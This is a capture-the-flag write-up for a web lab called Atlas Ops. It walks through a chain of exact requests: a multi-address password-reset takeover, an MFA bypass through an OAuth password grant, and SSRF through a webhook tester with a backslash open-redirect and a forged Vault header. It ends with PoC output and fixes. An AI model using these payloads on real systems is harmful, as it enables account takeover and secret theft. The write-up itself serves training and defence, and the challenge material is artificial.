# Atlas Ops

**Category:** Web · **Difficulty:** Hard · **Author:** fr1d4y

> Get the production deploy key out of Atlas Ops. No guessing or brute force is needed anywhere.

Every step is a bug class from public bug-bounty and pentest reports. The admin password, staff emails and the admin's TOTP seed are random per lab; the flag lives only in an internal Vault the web app cannot read directly.

## Bug chain
| # | Bug | Where | Real-world reference |
|---|-----|-------|----------------------|
| 1 | Source map shipped to production | `/static/js/app.min.js` → `app.min.js.map` with full `sourcesContent` | Source-map disclosure |
| 2 | Deprecated API version without authorization | `GET /api/v1/workspaces/:id/members` (v2 says 403) | OWASP API9:2023 Improper Inventory Management |
| 3 | Reset to a *list* of addresses: account found by any, link mailed to every one | `POST /api/v2/auth/password-reset {"email":[admin, you]}` | GitLab **CVE-2023-7028** |
| 4 | MFA not enforced on the OAuth password grant | `POST /api/v2/auth/token` with `client_id: atlas-cli` | "API tokens bypass 2FA" class |
| 5 | Webhook tester checks only the first URL and follows redirects | `POST /api/v2/admin/integrations/test` | SSRF via redirect |
| 6 | Open redirect that only rejects `//` | `/auth/continue?next=` → `/\vault:8200/...` is read as `//vault:8200` | WHATWG backslash normalisation |
| 7 | Vault's SSRF header is attacker-controlled | the tester forwards custom headers; Vault wants `X-Vault-Request: true` (412 without) | Vault's real SSRF protection |

## Step by step
1. Pass the browser check, register (name, company, email, password); mail goes to the app's own **Inbox**.
2. `app.min.js` ends with `sourceMappingURL=app.min.js.map`. Its `sourcesContent` shows `/api/v1/workspaces/${id}/members`, `STAFF_WORKSPACE_ID = 1`, the `atlas-cli` password grant and the admin webhook tester.
3. `GET /api/v2/workspaces/1/members` → 403; `GET /api/v1/workspaces/1/members` → the staff list with the admin (`<name>.<random>@atlas-ops.ctf`, `mfa_enabled: true`).
4. `POST /api/v2/auth/password-reset {"email":["<admin>","<your registered email>"]}`. Order matters: the **first** matching address picks the account. The admin's link (`/auth/reset?token=…`, 30 min) arrives in your inbox (`GET /api/v2/inbox`). Set a new password.
5. Web login now stops at `/auth/mfa` (5 tries per login, 10 per 15 min: no brute force). The CLI grant does not check MFA:
   `POST /api/v2/auth/token {"grant_type":"password","client_id":"atlas-cli","username":"<admin>","password":"<new>"}` → `access_token`.
6. `GET /api/v2/admin/settings` (Bearer): `secrets_backend: http://vault:8200`, KV path `secret/atlas/prod`, `internal_api: http://api.atlas-ops.ctf:3000`, allowlist `hooks.slack.com, *.atlas-ops.ctf`.
7. Direct `{"url":"http://vault:8200/..."}` → `host_not_allowed`.
8. Through the allowed internal host and the open redirect:
   `{"url":"http://api.atlas-ops.ctf:3000/auth/continue?next=/\\vault:8200/v1/secret/data/atlas/prod","method":"GET"}` → Vault answers **412 missing X-Vault-Request**.
9. Same with `"headers":{"X-Vault-Request":"true"}` → `data.data.deploy_key` is the flag.

## One-command PoC
```
pip install requests
python3 solve.py https://<instance>.euN.ctf.bracken.sh
```
Tested run:
```
[*] waiting for the lab (starting) ...
[*] lab: https://lab-xxxx.euN.ctf.bracken.sh
[+] proof-of-work gate passed
[0] registered testere5b5cf@example.ctf
[1] source map ['../src/api.js', '../src/admin.js', '../src/main.js']: /api/v1 members, atlas-cli grant, staff workspace #1
[2] v2 -> 403, v1 leaks the admin: imogen.haddad.4d1ff6@atlas-ops.ctf (mfa=True)
[3] the admin's reset link landed in my inbox; admin password changed
[4] web login wants TOTP; POST /api/v2/auth/token (atlas-cli) returned a bearer token
[5] settings: vault=http://vault:8200, internal_api=http://api.atlas-ops.ctf:3000; direct -> host_not_allowed
[6] via the open redirect without the header: HTTP 412 {"errors":["missing required X-Vault-Request header"]}
[7] with X-Vault-Request: http://vault:8200/v1/secret/data/atlas/prod
[+] flag: OVERPASS{local_atlas_ops_console_cdb94768}
```

## Catches
- `[you, admin]` resets **your** account; `admin` alone sends the link only to the admin.
- `//`, `https:`, `@`, IP and decimal-IP tricks are blocked; only `/\` gets through (in JSON write `\\`).
- `client_id` must be exactly `atlas-cli`.

## What a solve leaves
nginx: `app.min.js.map` → `/api/v1/workspaces/1/members` → `/api/v2/auth/password-reset` → `/api/v2/inbox` → `/auth/reset` → `/auth/login` (to `/auth/mfa`) → `/api/v2/auth/token` → `/api/v2/admin/settings` → `/integrations/test` ×2–3. Vault container: `GET /v1/secret/data/atlas/prod` 412 then 200.

## Fix
Don't ship source maps; retire old API versions or give them the same authorization; one verified address per reset; enforce MFA on every token grant; validate every redirect hop (or disable redirects) in server-side fetchers; use a strict open-redirect allowlist.
